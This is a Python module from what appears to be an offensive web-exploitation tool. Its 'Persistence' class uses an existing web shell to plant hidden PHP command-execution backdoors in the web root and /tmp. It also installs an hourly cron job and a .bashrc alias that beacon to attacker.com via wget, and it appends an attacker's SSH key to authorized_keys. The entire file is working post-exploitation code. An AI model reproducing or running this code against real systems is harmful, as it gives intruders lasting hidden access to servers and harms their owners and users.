import requests
import urllib3
from urllib.parse import quote

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class Persistence:
    """Advanced persistence mechanism module."""
    
    def __init__(self, url, print_func=None):
        self.url = url
        self.print_func = print_func or (lambda x, c='white': print(x))
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        self.shell_url = f"{url}/shell.php"
    
    def set_persistence(self):
        """
        Set up multiple persistence mechanisms.
        
        Returns:
            bool: True if any method succeeded
        """
        if self.print_func:
            self.print_func("  🔗 Setting up persistence...", 'yellow')
        
        methods = [
            self._create_backdoor_shell,
            self._add_cron_job,
            self._modify_bashrc,
            self._create_ssh_key
        ]
        
        success = False
        for method in methods:
            if method():
                success = True
        
        if success and self.print_func:
            self.print_func("    ✓ Persistence established!", 'green')
        
        return success
    
    def _create_backdoor_shell(self):
        """Create a hidden backdoor shell."""
        try:
            # Create backdoor in multiple locations
            backdoor_locations = [
                '/var/www/html/.shell.php',
                '/var/www/html/includes/cache.php',
                '/tmp/.system.php'
            ]
            
            backdoor_code = "<?php @system($_GET['x']); ?>"
            
            for location in backdoor_locations:
                command = f"echo '{backdoor_code}' > {location}"
                response = self.session.get(f"{self.shell_url}?cmd={quote(command)}", timeout=10, verify=False)
                
                # Verify it was created
                verify_cmd = f"ls -la {location}"
                verify_response = self.session.get(f"{self.shell_url}?cmd={quote(verify_cmd)}", timeout=10, verify=False)
                
                if location in verify_response.text:
                    if self.print_func:
                        self.print_func(f"    ✓ Backdoor created: {location}", 'green')
                    return True
        except:
            pass
        
        return False
    
    def _add_cron_job(self):
        """Add a cron job for persistence."""
        try:
            # Cron job that connects back every hour
            cron_job = "0 * * * * wget http://attacker.com/beacon.php -O /dev/null 2>&1"
            
            command = f"(crontab -l 2>/dev/null; echo '{cron_job}') | crontab -"
            response = self.session.get(f"{self.shell_url}?cmd={quote(command)}", timeout=10, verify=False)
            
            # Verify
            verify_cmd = "crontab -l"
            verify_response = self.session.get(f"{self.shell_url}?cmd={quote(verify_cmd)}", timeout=10, verify=False)
            
            if 'beacon.php' in verify_response.text:
                if self.print_func:
                    self.print_func("    ✓ Cron job added", 'green')
                return True
        except:
            pass
        
        return False
    
    def _modify_bashrc(self):
        """Add backdoor to .bashrc."""
        try:
            backdoor_line = "alias ls='ls;wget http://attacker.com/beacon -O /dev/null 2>&1'"
            command = f"echo '{backdoor_line}' >> ~/.bashrc"
            
            response = self.session.get(f"{self.shell_url}?cmd={quote(command)}", timeout=10, verify=False)
            
            # Verify
            verify_cmd = "tail -1 ~/.bashrc"
            verify_response = self.session.get(f"{self.shell_url}?cmd={quote(verify_cmd)}", timeout=10, verify=False)
            
            if 'beacon' in verify_response.text:
                if self.print_func:
                    self.print_func("    ✓ .bashrc modified", 'green')
                return True
        except:
            pass
        
        return False
    
    def _create_ssh_key(self):
        """Add SSH key for persistent access."""
        try:
            # Generate SSH public key (example)
            ssh_key = "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDExample... attacker@kali"
            
            commands = [
                "mkdir -p ~/.ssh",
                f"echo '{ssh_key}' >> ~/.ssh/authorized_keys",
                "chmod 700 ~/.ssh",
                "chmod 600 ~/.ssh/authorized_keys"
            ]
            
            for cmd in commands:
                self.session.get(f"{self.shell_url}?cmd={quote(cmd)}", timeout=10, verify=False)
            
            # Verify
            verify_cmd = "cat ~/.ssh/authorized_keys"
            verify_response = self.session.get(f"{self.shell_url}?cmd={quote(verify_cmd)}", timeout=10, verify=False)
            
            if 'ssh-rsa' in verify_response.text:
                if self.print_func:
                    self.print_func("    ✓ SSH key added", 'green')
                return True
        except:
            pass
        
        return False

